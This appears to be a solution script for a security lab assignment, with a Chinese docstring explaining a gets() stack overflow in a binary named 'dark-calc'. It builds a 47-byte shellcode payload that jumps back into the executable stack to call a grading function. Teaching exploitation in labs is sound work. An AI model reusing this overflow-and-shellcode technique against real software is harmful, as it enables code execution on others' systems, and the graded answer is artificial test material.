#!/usr/bin/env python3
"""任务 2：构造 attack/dark-calc 的 payload（在栈上执行 shellcode）。

思路
----
dark-calc 在构造函数 init_fixed_stack() 里用 mmap 把「调用栈」映射到
固定地址 0x721000001000 ~ 0x721000801000，权限是 RWX；
随后 __wrap_main 把 rsp 设成 fixed_stack_top = 0x721000801000。
所以 input() 的 16 字节缓冲区永远位于 0x721000800fd0，
而且这块内存可执行 —— 写在里面的字节可以直接被当作指令运行。

input() 的栈帧（绝对地址）：

    0x721000800fd0  expression[16]     <- gets() 写入
    0x721000800fe0  saved rbp
    0x721000800fe8  返回地址           <- 改成 0x721000800fd0，跳回缓冲区开头
    0x721000800ff0  main 的 saved rbp
    0x721000801000  守护页（PROT_NONE），距离缓冲区只有 0x30 字节！

可用空间只有 0x30 = 48 字节（还要留 1 字节给 gets() 补的 '\\0'），
所以 shellcode 必须非常短：

    bf 04 00 00 00           mov  edi, 4          ; 第 1 个参数放进 rdi
    48 b8 87 1a 40 00 ...    mov  rax, 0x401a87   ; grade_eval
    ff d0                    call rax             ; 顺便让 rsp 错位 8 字节
    eb 0d                    jmp  +13             ; 跳过下面的返回地址槽
    90 90 90 90 90                                ; nop 填充
    <8 字节：0x721000800fd0>                       ; 被 leave/ret 消费的返回地址
    50                       push rax             ; 再挪 8 字节，恢复栈对齐
    68 c3 1a 40 00           push 0x401ac3        ; main
    c3                       ret                  ; 回到 main

回到 main 之后它会再次调用 input()，此时 gets() 读到 EOF 直接返回，
input() 里走 puts(answer); exit(0) 分支，进程干净退出。
"""
import struct
import sys

BUF = 0x721000800FD0          # expression 的地址（由 init_fixed_stack 固定）
GRADE_EVAL = 0x401A87
MAIN = 0x401AC3

shellcode = bytes.fromhex(
    "bf 04 00 00 00"                    # mov edi, 4
    "48 b8 87 1a 40 00 00 00 00 00"     # mov rax, grade_eval
    "ff d0"                             # call rax
    "eb 0d"                             # jmp 到偏移 0x20
    "90 90 90 90 90"                    # nop 填充
)
assert len(shellcode) == 0x18

payload = shellcode
payload += struct.pack("<Q", BUF)       # 新的返回地址 -> 指向缓冲区开头的 shellcode
payload += bytes.fromhex(
    "50"                                # push rax（把 rsp 再挪 8 字节，保证对齐）
    "68 c3 1a 40 00"                    # push main
    "c3"                                # ret
)
payload += b"\x90" * 8                  # 填充，总长 47 字节：
                                        # gets() 补的 '\0' 正好落在 RWX 区域的
                                        # 最后一个可用字节上，不会踩到守护页
payload += b"\n"

sys.stdout.buffer.write(payload)
